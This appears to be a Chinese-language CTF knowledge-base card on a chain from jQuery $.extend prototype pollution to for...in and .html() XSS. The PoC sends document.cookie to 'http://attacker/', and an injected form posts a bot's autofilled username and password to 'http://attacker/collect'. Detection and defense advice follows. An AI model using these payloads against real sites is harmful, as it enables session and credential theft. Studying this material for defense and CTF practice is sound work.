---
id: web-generic-xss-client-proto-pollution-forin-html-sink
title: 客户端原型污染 + for...in 继承键渲染：污染配置键经 .html() 写入 DOM 形成 XSS 打 bot
type: scenario
domain: web
path: web/generic/xss
technique: client-prototype-pollution-forin-inherited-key-html-xss
tags:
- web
- xss
- prototype-pollution
- jquery
- client-side
- dom
- bot
cve:
- CVE-2019-11358
affected_versions: jQuery < 3.4.1（原文标记）
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1213
  verified_at: '2026-12-14T04:43:21+08:00'
  notes: 已对照原文全文核对：前端jquery低于3.4.1的extend深合并污染Object.prototype，for-in枚举配置对象继承键后经html写入DOM；原文对该链为文字加前端代码片段未逐步截图，卡片confidence medium与之一致；图04为攻击者页面收到flag。PoC未执行
url: /docs/web/generic/xss/web-generic-xss-client-proto-pollution-forin-html-sink/
draft: false
kb_aliases:
- jQuery extend 原型污染 XSS
- for...in 继承键 XSS
- 客户端原型污染 DOM XSS
- 污染配置对象渲染 XSS
- bot 凭据窃取 XSS
---

## 一句话结论

当页面用存在原型污染漏洞的旧版 jQuery `$.extend(true, ...)` 深合并服务端返回或用户可控的 JSON 时，攻击者写入的 `__proto__` 键会污染 `Object.prototype`；前端随后用 `for...in` 遍历配置对象并把 `obj[key]` 交给 `.html()` 渲染时，遍历会枚举到继承键，攻击者控制的 HTML/脚本被写入 DOM 形成 XSS，可对访问页面的 bot/管理员实施凭据窃取。

## 原理

- **污染源（jQuery 深合并）**：`$.extend(true, target, source)` 递归合并对象；旧版 jQuery（CVE-2019-11358，3.4.0 修复；原文写作 <3.4.1）对 `__proto__` 键不设防。服务端返回的 JSON 中 `"__proto__"` 经 `JSON.parse` 是自有可枚举键，被递归合并时逐层下钻到 `Object.prototype` 并写入攻击者键值。
- **传播**：前端把接口数据逐条 `$.extend(true, allNode, datas[i])` 合并；一旦某条数据含 `__proto__`，污染即写入全局原型，同页面所有普通对象都继承该键。
- **sink（for...in + .html()）**：`for (key in obj)` 枚举对象自身**以及原型链上所有可枚举属性**；被污染键会出现在循环里。渲染代码 `element = $("li[type='"+key+"']"); element.find("span.content").html(obj[key])` 把继承键对应的攻击者字符串当作 HTML 写入 DOM，jQuery `.html()` 会解析并执行内联 `<script>`/事件属性，形成 XSS。
- **为什么成立**：`for...in` 的枚举语义让原型上的攻击者键“伪装”成配置项；`.html()` 不做转义。污染键需要与页面存在的渲染目标 `type` 匹配（如日志区的 `li[type=logger]`），因此利用前先枚举页面元素，找一个有对应 `li[type]` 且内容容器为 `.content` 的键。
- **打 bot 的闭环**：bot/管理员的自动化脚本按固定选择器（如 `//input[@name='username']`、`//input[@name='password']`）填写登录表单；注入的表单若使用同样的 `name` 并把 `action` 指向攻击者服务器，bot 自己的自动填充就会把管理员用户名/密码（常即 flag）提交给攻击者。

## 触发条件

- 前端使用 jQuery < 3.4.0（原文写 <3.4.1），且以 `$.extend(true, ...)` 合并攻击者可影响的 JSON（服务端存储后返回、接口响应、URL 参数等）；
- 前端存在 `for...in` 遍历对象并用 `.html()`/`innerHTML` 渲染键值的代码；
- 页面存在与污染键匹配的渲染元素（如 `li[type=logger]` 及其 `.content` 容器）；
- 攻击者数据能被 bot/管理员会话加载（存储型场景）；
- 无 CSP 或 CSP 允许内联脚本/事件属性。

## 利用步骤

1. 审计前端：找 `$.extend(true, ...)` 的数据来源，以及 `for...in` + `.html()` 的渲染目标；枚举页面 `li[type=...]` 元素，确定可命中的污染键（如 `logger`）。
2. 通过业务提交接口把带 `__proto__` 的数据存入服务端，例如 `{"__proto__":{"logger":"<script>location='http://attacker/'</script>"}}`；确认接口返回/页面加载时该 JSON 会进入前端深合并。
3. 诱导或等待 bot/管理员打开列表页：页面加载时 `$.extend` 污染原型，`for...in` 枚举到继承键，命中元素后 `.html()` 注入脚本。
4. 若目标是 bot 自动填写的凭据，注入与 bot 选择器同名的表单字段（`name=username`/`name=password`），`action` 指向攻击者服务器，让 bot 自行填入并提交。
5. 在攻击者服务器收取回连数据/表单提交；验证页面 DOM 中出现注入节点或收到凭据。

## PoC

前端脆弱结构（合并 + 遍历渲染）：

```javascript
// 1) 服务端返回的数据项（攻击者预先提交并存储）
var datas = [JSON.parse('{"__proto__":{"logger":"<script>window.location=\'http://attacker/?c=\'+document.cookie</script>"}}')];

// 2) 深合并（jQuery < 3.4.0）：污染 Object.prototype.logger
var allNode = {};
$.extend(true, allNode, datas[0]);

// 3) 渲染循环：for...in 枚举到继承键 logger，命中 li[type=logger] 后写入 HTML
var hints = {header: "自定义内容", notice: "自定义公告", wiki: "自定义wiki", button: "自定义内容", message: "自定义留言内容"};
for (var key in hints) {
  var element = $("li[type='" + key + "']");
  if (element.length) {
    element.find("span.content").html(hints[key]);
  }
}
```

打 bot 凭据的表单变体：

```html
<form action="http://attacker/collect" method="POST">
  <input name="username">
  <input name="password" type="password">
</form>
```

bot 的 selenium 脚本按 `//input[@name='username']`/`//input[@name='password']` 填充并提交时，凭据被送到攻击者服务器。

本地验证污染传播（旧版 jQuery）：

```javascript
$.extend(true, {}, JSON.parse('{"__proto__":{"logger":"<b>x</b>"}}'));
for (var k in {}) console.log(k);   // logger（旧版输出；3.4.0+ 不再污染）
```

## 变体与关联

- [[web-nodejs-prototype-pollution-library-sinks]]：jQuery `$.extend(true)`（CVE-2019-11358）作为污染 sink 的速查与版本说明。
- [[web-generic-xss-client-prototype-pollution-library-wrapmap-gadget]]：同为“客户端原型污染 → XSS”，但 gadget 在库内部（wrapMap/fragment properties）；本卡的 sink 是应用自身的 `for...in` + `.html()`。
- [[web-generic-xss-client-prototype-pollution-normalization-bypass]]：污染 sanitizer 白名单的对照思路。
- [[web-nodejs-prototype-pollution-forin-inherited-command-exec]]：服务端 `for...in` 继承键被枚举进 `exec` 的同构思路（sink 不同）。
- 变体：污染键换成页面上其它 `li[type]`；值改用事件属性、iframe、跳转脚本；数据来源可为 URL 参数解析、postMessage 等前端合并入口。
- 边界：jQuery ≥3.4.0、遍历改为 `Object.keys`/自有属性、渲染改用 `.text()`、CSP 禁止内联时链断。

## 检测与防御

- 检测：接口请求/响应 JSON 中出现 `__proto__` 键；页面加载后 `Object.prototype` 出现异常可枚举键；`for...in` 渲染循环处理了非预期键；bot 访问页面前后出现外连请求或表单提交到外部域。
- 防御：升级 jQuery ≥3.4.0；不要用 `$.extend(true)` 合并不可信 JSON，改用 `Object.create(null)` 容器或显式白名单拷贝；遍历用 `Object.keys`/`Object.hasOwn`；渲染用户内容用 `.text()`/转义；部署 CSP 限制内联脚本与外连。
